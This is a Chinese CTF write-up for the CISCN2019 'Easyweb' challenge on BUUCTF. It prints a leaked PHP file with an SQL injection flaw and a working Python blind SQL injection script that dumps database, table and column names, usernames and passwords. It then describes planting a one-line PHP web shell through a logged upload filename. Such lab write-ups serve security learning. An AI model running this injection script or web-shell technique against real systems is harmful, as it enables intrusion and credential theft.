---
title: "[CISCN2019 总决赛 Day2 Web1]Easyweb"
category: "笔记"
date: "2024-05-30T03:58:00+08:00"
slug: "buu-ciscn2019-web1-easyweb"
excerpt: "考点 信息收集，sql数据库爆破。进来之后是登录页面但是没有注册路径所以我们尝试抓包和扫后台 可以看到robots.txt中放了东西 然后在页面源代码中可以看到 访问image.php.bak…"
tags: ["CTF","BUUCTF","Web"]
image: "/assets/template/hero-music.webp"
cardPosition: "50% 50%"
---

## 考点 信息收集，sql数据库爆破

进来之后是登录页面但是没有注册路径所以我们尝试抓包和扫后台
可以看到robots.txt中放了东西

![](/assets/legacy/025f158cb80d.webp)

然后在页面源代码中可以看到

![](/assets/legacy/4144a8700064.webp)

访问image.php.bak

```
<﻿?php
include "config.php";

$id=isset($_GET["id"])?$_GET["id"]:"1";
$path=isset($_GET["path"])?$_GET["path"]:"";

$id=addslashes($id);
$path=addslashes($path);

$id=str_replace(array("\\0","%00","\\'","'"),"",$id);
$path=str_replace(array("\\0","%00","\\'","'"),"",$path);

$result=mysqli_query($con,"select * from images where id='{$id}' or path='{$path}'");
$row=mysqli_fetch_array($result,MYSQLI_ASSOC);

$path="./" . $row["path"];
header("Content-Type: image/jpeg");
readfile($path);
```

可以看到有sql直接上脚本

```python
import requests
import time

def exp(url_format,length=None):
    rlt = ''
    url  = url_format
    if length==None:
        length = 30
    for l in range(1,length+1):
    #从可打印字符开始
        begin = 32
        ends = 126
        tmp = (begin+ends)//2
        while begin<ends:
            r = requests.get(url.format(l,tmp))
            if r.content!=b'':
                begin = tmp+1
                tmp = (begin+ends)//2
            else:
                ends = tmp
                tmp = (begin+ends)//2
        #酌情删除，毕竟一般库表列里都没有空格
        if tmp==32:
            break
        rlt+=chr(tmp)
        print(rlt)
    return rlt.rstrip()
url ='http://2ac83b38-e133-460f-9b1f-a476df375e00.node5.buuoj.cn:81/image.php?id=\\0&path=or%20ord(substr(database(),{},1))>{}%23'
print('数据库名为：',exp(url))
#database 得到了是ciscnfinal，接下来用其16进制表示
url ='http://2ac83b38-e133-460f-9b1f-a476df375e00.node5.buuoj.cn:81/image.php?id=\\0&path=or%20ord(substr((select%20group_concat(table_name)%20from%20information_schema.tables%20where%20table_schema=0x636973636e66696e616c),{},1))>{}%23'
print('表名为：',exp(url))
url ='http://2ac83b38-e133-460f-9b1f-a476df375e00.node5.buuoj.cn:81/image.php?id=\\0&path=or%20ord(substr((select%20group_concat(column_name)%20from%20information_schema.columns%20where%20table_schema=0x636973636e66696e616c and table_name=0x7573657273),{},1))>{}%23'
print('列名为：',exp(url))
url ='http://2ac83b38-e133-460f-9b1f-a476df375e00.node5.buuoj.cn:81/image.php?id=\\0&path=or%20ord(substr((select%20group_concat(username)%20from%20users),{},1))>{}%23'
print('用户名为：',exp(url))
url ='http://2ac83b38-e133-460f-9b1f-a476df375e00.node5.buuoj.cn:81/image.php?id=\\0&path=or%20ord(substr((select%20group_concat(password)%20from%20users),{},1))>{}%23'
print('密码为：',exp(url))
```

![](/assets/legacy/f6d7e3d0d7b7.webp)

![](/assets/legacy/47eb7a741fba.webp)

可以得到账户密码,登陆后发现是文件上传

![](/assets/legacy/dcff9df394d1.webp)

尝试上传同时抓包

![](/assets/legacy/d227673e6ae5.webp)

发现直接把文件名存到log.php了
所以我们把文件名改成一句话木马

![](/assets/legacy/5b97221e64aa.webp)

![](/assets/legacy/748ac1b8220c.webp)

直接蚁剑连

![](/assets/legacy/ab6b667e0800.webp)
